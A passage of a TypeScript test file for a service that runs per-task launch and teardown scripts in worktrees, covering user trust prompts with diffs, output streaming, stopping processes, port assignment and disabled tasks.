    expect(before.personalTools).toEqual(["audio/mix", "notify"]);
    expect(before.personalFlows).toEqual(["improve"]);
    expect(before.repos).toHaveLength(2);
    expect(before.repos).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ flowScripts: [], tools: ["notify"] }),
        expect.objectContaining({
          flows: [],
          flowScripts: [".verdikt/scripts/mine.sh"],
          tools: [],
        }),
      ]),
    );
    expect(after).toMatchObject({
      personalFlows: [],
      personalTools: [],
      personalMcpServers: [],
    });
    expect(after.repos).toEqual(before.repos);
  });

  it("asks about a changed script with its diff from the version last trusted", async () => {
    bed = await bootScripts();
    await trustedRun();
    bed.processes.exit(FIRST_PID, { code: 0, signal: null, error: null });
    await settled(1, ["passed"]);
    bed.scripts.write(bed.launchOf(WORKTREE), `${LAUNCH}pnpm db:migrate\n`);

    const asked = await bed.service.run(scriptTaskId(1), "launch");

    expect(asked.state.question).toMatchObject({
      kind: "changed",
      lineCount: 4,
      diff: {
        added: 1,
        removed: 0,
        lines: [
          { change: "same", before: 1, after: 1 },
          { change: "same", before: 2, after: 2 },
          { change: "same", before: 3, after: 3 },
          {
            change: "added",
            before: null,
            after: 4,
            text: "pnpm db:migrate",
          },
        ],
      },
    });
  });

  it("refuses with SCRIPT.WORKTREE_NOT_READY for a task whose worktree is not ready", async () => {
    bed = await bootScripts();

    await expect(
      bed.views.view(scriptTaskId(9), "launch"),
    ).rejects.toMatchObject({ code: "SCRIPT.WORKTREE_NOT_READY" });
    await expect(
      bed.service.run(scriptTaskId(9), "launch"),
    ).rejects.toMatchObject({ code: "SCRIPT.WORKTREE_NOT_READY" });
    expect(
      bed.module.get(ScriptWatchService).status(`${scriptTaskId(9)}:launch`),
    ).toBeNull();
  });

  it("streams what follows a cursor while the script runs, and ends with how it ended", async () => {
    bed = await bootScripts();
    bed.scripts.write(bed.launchOf(WORKTREE), LAUNCH);
    const asked = await startTask();
    await bed.service.approve({
      taskId: scriptTaskId(1),
      script: "launch",
      fingerprint: asked.state.question?.fingerprint ?? "",
    });
    bed.processes.write(FIRST_PID, { stream: "out", text: "one\ntwo\n" });
    const changes = bed.service.watchRun({
      taskId: scriptTaskId(1),
      script: "launch",
      after: 1,
    });

    const first = await changes.next();
    bed.processes.write(FIRST_PID, { stream: "out", text: "three\n" });
    const second = await changes.next();
    bed.processes.exit(FIRST_PID, { code: 0, signal: null, error: null });
    const last = await changes.next();
    const done = await changes.next();

    expect(first.value).toEqual({
      state: {
        status: "running",
        question: null,
        runningSince: "2026-01-01T00:00:00.000Z",
        end: null,
      },
      port: 4300,
      lines: [{ n: 1, stream: "out", text: "two" }],
      dropped: 0,
      next: 2,
    });
    expect(second.value).toEqual({
      state: null,
      port: null,
      lines: [{ n: 2, stream: "out", text: "three" }],
      dropped: 0,
      next: 3,
    });
    expect(last.value).toMatchObject({
      state: { status: "passed" },
      lines: [],
      next: 3,
    });
    expect(done.done).toBe(true);
  });

  it("never cuts a launch by itself, says since when it runs, and stops it when asked", async () => {
    bed = await bootScripts();
    bed.scripts.write(bed.launchOf(WORKTREE), LAUNCH);
    const asked = await startTask();
    const live = bed.service.watchLive({});
    await expect(live.next()).resolves.toMatchObject({
      value: { scripts: [] },
    });
    await bed.service.approve({
      taskId: scriptTaskId(1),
      script: "launch",
      fingerprint: asked.state.question?.fingerprint ?? "",
    });
    const started = bed.clock.now().toISOString();
    bed.clock.advance(3 * 60 * 60_000);

    const running = await bed.views.view(scriptTaskId(1), "launch");
    const listed = await live.next();
    const stopped = await bed.service.stopped({
      taskId: scriptTaskId(1),
      script: "launch",
    });
    const after = await live.next();

    expect(bed.processes.spawned[0]).not.toHaveProperty("timeoutMs");
    expect(running.state).toMatchObject({
      status: "running",
      runningSince: started,
    });
    expect(listed.value).toEqual({
      scripts: [
        {
          id: expect.any(String),
          taskId: scriptTaskId(1),
          script: ".verdikt/launch.sh",
        },
      ],
    });
    expect(stopped.state).toMatchObject({
      status: "failed",
      runningSince: null,
      end: { failure: "stopped" },
    });
    expect(after.value).toEqual({ scripts: [] });
  });

  it("stops nothing when the script asked for is not running", async () => {
    bed = await bootScripts();
    bed.scripts.write(bed.launchOf(WORKTREE), LAUNCH);
    await startTask();
    const other = vi.spyOn(bed.module.get(ProcessService), "reapOwner");

    const asked = await bed.service.stopped({
      taskId: scriptTaskId(1),
      script: "launch",
    });

    expect(asked.state.status).toBe("waiting");
    expect(other).not.toHaveBeenCalled();
  });

  it("fails launch as not prepared, logs why and does not throw, when it cannot run on a ready worktree", async () => {
    bed = await bootScripts();
    await startTask(2, "Add billing");
    vi.spyOn(bed.module.get(RepoService), "get").mockRejectedValueOnce(
      new Error("boom"),
    );

    await bed.service.handle(
      new WorktreeReadyEvent(scriptTaskId(2), "/code/platform", WORKTREE),
    );

    const failed = await bed.views.view(scriptTaskId(2), "launch");
    expect(failed.state).toMatchObject({
      status: "failed",
      end: { failure: "prepare", exitCode: null, signal: null },
    });
    expect(bed.processes.spawned).toHaveLength(0);
    expect(bed.logger.entries.map((entry) => entry.message)).toContain(
      "launch could not be run on a ready worktree",
    );
  });

  describe("the seam of a task's processes", () => {
    const refused = { code: "SCRIPT.LAUNCH_NOT_PASSED" };

    it("gives the shell its worktree and its ports once launch passed or is absent, and refuses it before", async () => {
      bed = await bootScripts();
      bed.scripts.write(bed.launchOf(BILLING), LAUNCH);
      await startTask(1, "Fix the login");
      await startTask(2, "Add billing");

      const absent = await shellPlaceOf(1);
      await expect(shellPlaceOf(2)).rejects.toMatchObject(refused);
      await bed.service.decline({ taskId: scriptTaskId(2), script: "launch" });
      await expect(shellPlaceOf(2)).rejects.toMatchObject(refused);
      await bed.service.run(scriptTaskId(2), "launch");
      await trustLaunch(2);
      await expect(shellPlaceOf(2)).rejects.toMatchObject(refused);
      bed.processes.exit(FIRST_PID, { code: 3, signal: null, error: null });
      await settled(2, ["failed"]);
      await expect(shellPlaceOf(2)).rejects.toMatchObject(refused);
      await bed.service.run(scriptTaskId(2), "launch");
      bed.processes.exit(FIRST_PID + 1, { code: 0, signal: null, error: null });
      const passed = await settled(2, ["passed"]);

      expect(absent).toEqual({
        cwd: WORKTREE,
        env: { VERDIKT_PORT: "4300" },
      });
      expect(passed.port).toBe(4310);
      await expect(shellPlaceOf(2)).resolves.toEqual({
        cwd: BILLING,
        env: { VERDIKT_PORT: "4310" },
      });
      await expect(shellPlaceOf(9)).rejects.toMatchObject({
        code: "SCRIPT.WORKTREE_NOT_READY",
      });
    });

    it("stops in one call the launch under way and every process of the worktree, and leaves the other tasks and the file scans alone", async () => {
      bed = await bootScripts();
      bed.scripts.write(bed.launchOf(WORKTREE), LAUNCH);
      await startTask(1, "Fix the login");
      await startTask(2, "Add billing");
      await trustLaunch(1);
      const processes = bed.module.get(ProcessService);
      const shell = await processes.start({
        owner: { kind: "worktree", id: scriptTaskId(1) },
        command: "zsh",
        args: ["-l"],
        cwd: WORKTREE,
      });
      const other = await processes.start({
        owner: { kind: "worktree", id: scriptTaskId(2) },
        command: "zsh",
        args: ["-l"],
        cwd: BILLING,
      });
      const scan = await processes.start({
        owner: { kind: "worktree-files", id: scriptTaskId(1) },
        command: "rg",
        args: ["--files"],
        cwd: WORKTREE,
      });
      let otherEnded = false;
      void other.exited.then(() => {
        otherEnded = true;
      });
      let scanEnded = false;
      void scan.exited.then(() => {
        scanEnded = true;
      });

      await bed.service.stop(scriptTaskId(1));

      const stopped = await bed.views.view(scriptTaskId(1), "launch");
      expect(stopped.state).toMatchObject({
        status: "failed",
        end: { failure: "stopped", exitCode: null, signal: "SIGTERM" },
      });
      await expect(shell.exited).resolves.toMatchObject({ signal: "SIGTERM" });
      expect(otherEnded).toBe(false);
      expect(scanEnded).toBe(false);
      await expect(shellPlaceOf(1)).rejects.toMatchObject(refused);
    });

    it("stops the launch the user asks to stop, and leaves the terminals of its worktree alone", async () => {
      bed = await bootScripts();
      bed.scripts.write(bed.launchOf(WORKTREE), LAUNCH);
      await startTask(1, "Fix the login");
      await trustLaunch(1);
      const processes = bed.module.get(ProcessService);
      const shell = await processes.start({
        owner: { kind: "worktree", id: scriptTaskId(1) },
        command: "zsh",
        args: ["-l"],
        cwd: WORKTREE,
      });
      let shellEnded = false;
      void shell.exited.then(() => {
        shellEnded = true;
      });

      const stopped = await bed.service.stopped({
        taskId: scriptTaskId(1),
        script: "launch",
      });

      expect(stopped.state).toMatchObject({
        status: "failed",
        end: { failure: "stopped" },
      });
      expect(shellEnded).toBe(false);
    });

    it("stops a launch asked to stop while its process was still starting", async () => {
      bed = await bootScripts();
      bed.scripts.write(bed.launchOf(WORKTREE), LAUNCH);
      await startTask(1, "Fix the login");
      const spawnFollowing = bed.processes.spawnFollowing.bind(bed.processes);
      const gate = Promise.withResolvers<void>();
      const held = Promise.withResolvers<void>();
      vi.spyOn(bed.processes, "spawnFollowing").mockImplementationOnce(
        async (input) => {
          held.resolve();
          await gate.promise;
          return spawnFollowing(input);
        },
      );
      const trusting = trustLaunch(1);
      await held.promise;

      const stopping = bed.service.stopped({
        taskId: scriptTaskId(1),
        script: "launch",
      });
      gate.resolve();
      const [stopped] = await Promise.all([stopping, trusting]);

      expect(stopped.state).toMatchObject({
        status: "failed",
        end: { failure: "stopped" },
      });
    });

    type HeldStep = "read" | "trust";

    function holdOnce(step: HeldStep): {
      held: Promise<void>;
      release: () => void;
    } {
      const gate = Promise.withResolvers<void>();
      const held = Promise.withResolvers<void>();
      if (step === "read") {
        const read = bed.scripts.read.bind(bed.scripts);
        vi.spyOn(bed.scripts, "read").mockImplementationOnce(async (input) => {
          held.resolve();
          await gate.promise;
          return read(input);
        });
      } else {
        const trustService = bed.module.get(TrustService);
        const check = trustService.check.bind(trustService);
        vi.spyOn(trustService, "check").mockImplementationOnce(
          async (input) => {
            held.resolve();
            await gate.promise;
            return check(input);
          },
        );
      }
      return { held: held.promise, release: gate.resolve };
    }

    it.each<{
      outcome: string;
      step: HeldStep;
      prepare: () => Promise<void>;
      spawned: number;
    }>([
      {
        outcome: "finds no launch.sh",
        step: "read",
        prepare: async () => undefined,
        spawned: 0,
      },
      {
        outcome: "cannot read launch.sh",
        step: "read",
        prepare: async () => {
          bed.scripts.link(bed.launchOf(BILLING));
        },
        spawned: 0,
      },
      {
        outcome: "asks the user to trust launch.sh",
        step: "trust",
        prepare: async () => {
          bed.scripts.write(bed.launchOf(BILLING), LAUNCH);
        },
        spawned: 0,
      },
      {
        outcome: "finds launch.sh trusted",
        step: "trust",
        prepare: async () => {
          bed.scripts.write(bed.launchOf(WORKTREE), LAUNCH);
          bed.scripts.write(bed.launchOf(BILLING), LAUNCH);
          await startTask(1, "Fix the login");
          await trustLaunch(1);
        },
        spawned: 1,
      },
    ])(
      "fails as stopped, and starts and claims nothing, when stopped while launch is being read and it then $outcome",
      async ({ step, prepare, spawned }) => {
        bed = await bootScripts();
        await prepare();
        const { held, release } = holdOnce(step);
        await bed.createTask({ index: 2, title: "Add billing" });
        await held;

        const stopping = bed.service.stop(scriptTaskId(2));
        release();
        await stopping;

        const stopped = await bed.views.view(scriptTaskId(2), "launch");
        expect(stopped.state).toMatchObject({
          status: "failed",
          question: null,
          runningSince: null,
          end: { failure: "stopped", exitCode: null, signal: null },
        });
        expect(stopped.port).toBeNull();
        expect(bed.processes.spawned).toHaveLength(spawned);
      },
    );

    it("kills a launch whose process was still starting when stop arrived, and returns", async () => {
      bed = await bootScripts();
      bed.scripts.write(bed.launchOf(WORKTREE), LAUNCH);
      await startTask(1, "Fix the login");
      const spawnFollowing = bed.processes.spawnFollowing.bind(bed.processes);
      const gate = Promise.withResolvers<void>();
      const held = Promise.withResolvers<void>();
      vi.spyOn(bed.processes, "spawnFollowing").mockImplementationOnce(
        async (input) => {
          held.resolve();
          await gate.promise;
          return spawnFollowing(input);
        },
      );
      const trusting = trustLaunch(1);
      await held.promise;

      const stopping = bed.service.stop(scriptTaskId(1));
      const processes = bed.module.get(ProcessService);
      const reap = processes.reap.bind(processes);
      vi.spyOn(processes, "reap").mockImplementationOnce(async (id) => {
        await reap(id);
        throw new Error("the tree could not be read");
      });
      gate.resolve();
      await Promise.all([stopping, trusting]);
      expect(bed.logger.entries).toContainEqual(
        expect.objectContaining({
          message: "a script stopped while it started was not killed",
          fields: expect.objectContaining({
            taskId: scriptTaskId(1),
            script: "launch",
          }),
        }),
      );

      const stopped = await bed.views.view(scriptTaskId(1), "launch");
      expect(stopped.state).toMatchObject({
        status: "failed",
        end: { failure: "stopped", signal: "SIGTERM" },
      });
      expect(bed.processes.spawned).toHaveLength(1);
      expect(bed.processes.signals).toContainEqual(
        expect.objectContaining({ signal: "SIGTERM" }),
      );
    });

    it("starts nothing when stop arrives while a trusted launch waits for its ports", async () => {
      bed = await bootScripts();
      bed.scripts.write(bed.launchOf(WORKTREE), LAUNCH);
      await startTask(1, "Fix the login");
      const ports = bed.module.get(PortService);
      const claim = ports.claim.bind(ports);
      const gate = Promise.withResolvers<void>();
      const held = Promise.withResolvers<void>();
      vi.spyOn(ports, "claim").mockImplementationOnce(async (taskId) => {
        held.resolve();
        await gate.promise;
        return claim(taskId);
      });
      const trusting = trustLaunch(1);
      await held.promise;

      const stopping = bed.service.stop(scriptTaskId(1));
      gate.resolve();
      await Promise.all([stopping, trusting]);

      const stopped = await bed.views.view(scriptTaskId(1), "launch");
      expect(stopped.state).toMatchObject({
        status: "failed",
        end: { failure: "stopped", startedAt: null },
      });
      expect(bed.processes.spawned).toEqual([]);
    });

    it("runs teardown again when the page asks, once the task is off", async () => {
      bed = await bootScripts();
      bed.scripts.write(bed.launchOf(WORKTREE), LAUNCH);
      bed.scripts.write(`${WORKTREE}/.verdikt/teardown.sh`, LAUNCH);
      await startTask(1, "Fix the login");
      await trustLaunch(1);
      await turn(1, "off");
      await vi.waitFor(async () => {
        const view = await bed.views.view(scriptTaskId(1), "teardown");
        expect(view.state.status).toBe("waiting");
      });
      await bed.service.decline({
        taskId: scriptTaskId(1),
        script: "teardown",
      });

      const asked = await bed.service.run(scriptTaskId(1), "teardown");
      const teardown = await bed.service.approve({
        taskId: scriptTaskId(1),
        script: "teardown",
        fingerprint: asked.state.question?.fingerprint ?? "",
      });

      expect(asked.state.question?.kind).toBe("new");
      expect(teardown.state.status).toBe("running");
      expect(bed.processes.spawned).toHaveLength(2);
    });
  });

  describe("a task that is off runs nothing", () => {
    const taskOff = { code: "TASK.OFF" };

    it("refuses the shell of a task that is off, and gives it back once the task is on and launch has run again", async () => {
      bed = await bootScripts();
      await startTask();
      await turn(1, "off");

      await expect(shellPlaceOf(1)).rejects.toMatchObject(taskOff);
      await turn(1, "on");
      await settled(1, ["absent"]);
      await expect(shellPlaceOf(1)).resolves.toMatchObject({ cwd: WORKTREE });
    });

    it("starts no launch for a task that is off, whoever asks", async () => {
      bed = await bootScripts();
      bed.scripts.write(bed.launchOf(WORKTREE), LAUNCH);
      bed.scripts.write(bed.launchOf(BILLING), `${LAUNCH}echo billing\n`);
      await startTask(1, "Fix the login");
      await trustLaunch(1);
      bed.processes.exit(FIRST_PID, { code: 0, signal: null, error: null });
      await settled(1, ["passed"]);
      await startTask(2, "Add billing");
      await turn(1, "off");
      await turn(2, "off");

      const ran = await bed.service.run(scriptTaskId(1), "launch");
      bed.events.publish(
        new WorktreeReadyEvent(scriptTaskId(1), "/code/platform", WORKTREE),
      );
      await trustLaunch(2);

      expect(ran.state.status).toBe("passed");
      await expect(settled(1, ["passed"])).resolves.toMatchObject({
        state: { status: "passed" },
      });
      await expect(settled(2, ["waiting"])).resolves.toMatchObject({
        state: { status: "waiting" },
      });
      expect(bed.processes.spawned).toHaveLength(1);
    });

    it("starts no teardown the page asks for while the task is on", async () => {
      bed = await bootScripts();
      bed.scripts.write(`${WORKTREE}/.verdikt/teardown.sh`, LAUNCH);
      await startTask();

      const view = await bed.service.run(scriptTaskId(1), "teardown");

      expect(view.state).toEqual({
        status: "idle",
        question: null,
        runningSince: null,
        end: null,
      });
      expect(bed.processes.spawned).toEqual([]);
    });
  });
});
